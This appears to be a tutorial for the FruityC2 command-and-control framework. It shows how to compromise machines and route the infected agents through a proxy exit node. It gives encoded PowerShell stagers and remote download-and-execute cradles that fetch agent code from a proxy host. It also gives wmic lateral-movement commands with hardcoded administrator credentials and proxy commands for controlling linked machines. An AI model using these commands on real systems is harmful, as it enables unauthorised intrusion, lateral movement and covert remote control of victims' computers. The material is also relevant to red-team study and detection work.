FruityC2 Proxy can be used to route all the compromised machines (agents) to one single exit node. This allows us to reduce the number of nodes connected directly with the C2 server, and generates less noise on the ingress/egress point.

<img src="http://i.imgur.com/F1FwBoB.png" w-idth="760">

Commands:
<br>
`proxy_link`: Get all linked proxy<->agent (param: proxy port)
<br>
`proxy_kill`: Kill (stop) proxy (param: proxy port)
<br>
`proxy_reset`: Reset all agents linked with proxy (param: proxy port)
<br>
`push_agent`: Push agent-code into proxy (param: proxy port)
<br>

At the moment, all paths are fixed but in future releases, the paths could be changed using a profile same as with agents.
<br><br>

On “Generate Code” we have 3 sections now: **Stager**, **Proxy**, **Encoder**. 
Let compromise the machine that we are going to use as exit node.
In this example, I will use powershell-command.

<img src="http://i.imgur.com/C7OUWKj.png" w-idth="760">

I run the encoded command manually, but of course you can deliver this using any method.

<img src="http://i.imgur.com/L6OOL2r.png" w-idth="760">

Ok, we have an agent connected to FruityC2. This machine is going to be the only node connected directly with the external C2 server. 

<img src="http://i.imgur.com/DWQrT69.png" w-idth="760">

To route other machines through the exit node, we need to deploy FruityC2 Proxy. We can generate the code on section Proxy (Generate Code).
It is required to specify the port and the type. In this example I’m using port **8080**.

<img src="http://i.imgur.com/nQUq4Lb.png" w-idth="760">

It is important to mention that to deploy the Proxy we need to be Admins or we need to allow the port that we want to use with netsh first.
To deploy the Proxy, I’m using shell_job command from the current agent, using the encoded command from the previous step. 
Note: In this example the Proxy is executed in the same machine being used as an exit node, but this is not required, you can deploy the Proxy on any machine. 

Command: `shell_job cmd /C powershell -e JABkAG…`

<img src="http://i.imgur.com/pJbbbuu.png" w-idth="760">

**Note**: For the moment there isn’t a visual representation on FruityC2 interface showing if the proxy is running, but you can verify this, for example, checking if the port is now open.

FruityC2, allows us to push the agent-code into the Proxy, so then it can be used to compromise new machines without talking with the external servers to get the payload.
To push the agent-code we need to run: 
`push_agent proxy_machine proxy_port`

Command: `push_agent localhost 8080`

<img src="http://i.imgur.com/1TnXbUm.png" w-idth="760">

So now we can get the agent-code directly from the Proxy. We have different options to do this, but for this example I use the following command:

Command: `IEX ((new-object net.webclient).downloadstring('http://172.16.45.149:8080/get_agent'))`

As part of FruityC2 interface, we have now a powershell encoder that can be used to encode the above code.

<img src="http://i.imgur.com/1ESo4sa.png" w-idth="760">

I know that I’m able to use wmic to execute commands on a server in the network, and I want to control and route this server through FruityC2 Proxy. 

Command: `shell wmic /node:172.16.45.175 /user:administrator /password:x.123456 process call create "cmd.exe /c powershell -e SQBFAF…`

<img src="http://i.imgur.com/8NeURu1.png" w-idth="760">

After executing the above command, a new agent is deployed on the server and this agent is now connected to the proxy, but we need to link (sync) the exit node with the proxy to get the updated list of agents passing through the Proxy. We need to take this action every time that a new agent is connected to the Proxy.

Command: `proxy_link localhost 8080`

<img src="http://i.imgur.com/mABkJaB.png" w-idth="760">

As result of the proxy_link command, we can see a new machine in the list that has a different icon (link). This means that the machine is not connected directly to FruityC2, and is routed through another agent. 

`FruityC2<=>172.16.45.149<=>proxy<=>172.16.45.175`

<img src="http://i.imgur.com/vLyS4cy.png" w-idth="760">

We can execute any command on the linked nodes. The command is sent from the exit node to the Proxy, and is taken by the destination agent from the Proxy. The Proxy is passive waiting for agent’s actions.

Command: `shell whoami`

<img src="http://i.imgur.com/j25nGB5.png" w-idth="760">

I'm going to compromise another machine (WSTATION-C). On this example, I executed the command manually, to request and execute the agent-code from the proxy.

Command: `powershell -c "IEX ((new-object net.webclient).downloadstring('http://172.16.45.149:8080/get_agent'))"`

<img src="http://i.imgur.com/gUfASjE.png" w-idth="760">

Now we need link the new agent with the exit node. To do this we just need to execute proxy_link.

Command: `proxy_link localhost 8080`

<img src="http://i.imgur.com/nqG4PSg.png" w-idth="760">

We can see that now we have 2 agents connected to the Proxy

`FruityC2<=>172.16.45.149<=>proxy<=>172.16.45.175`
<br>
`FruityC2<=>172.16.45.149<=>proxy<=>172.16.45.137`

**Note**: There is no limit of agents that we can connect to the Proxy ;)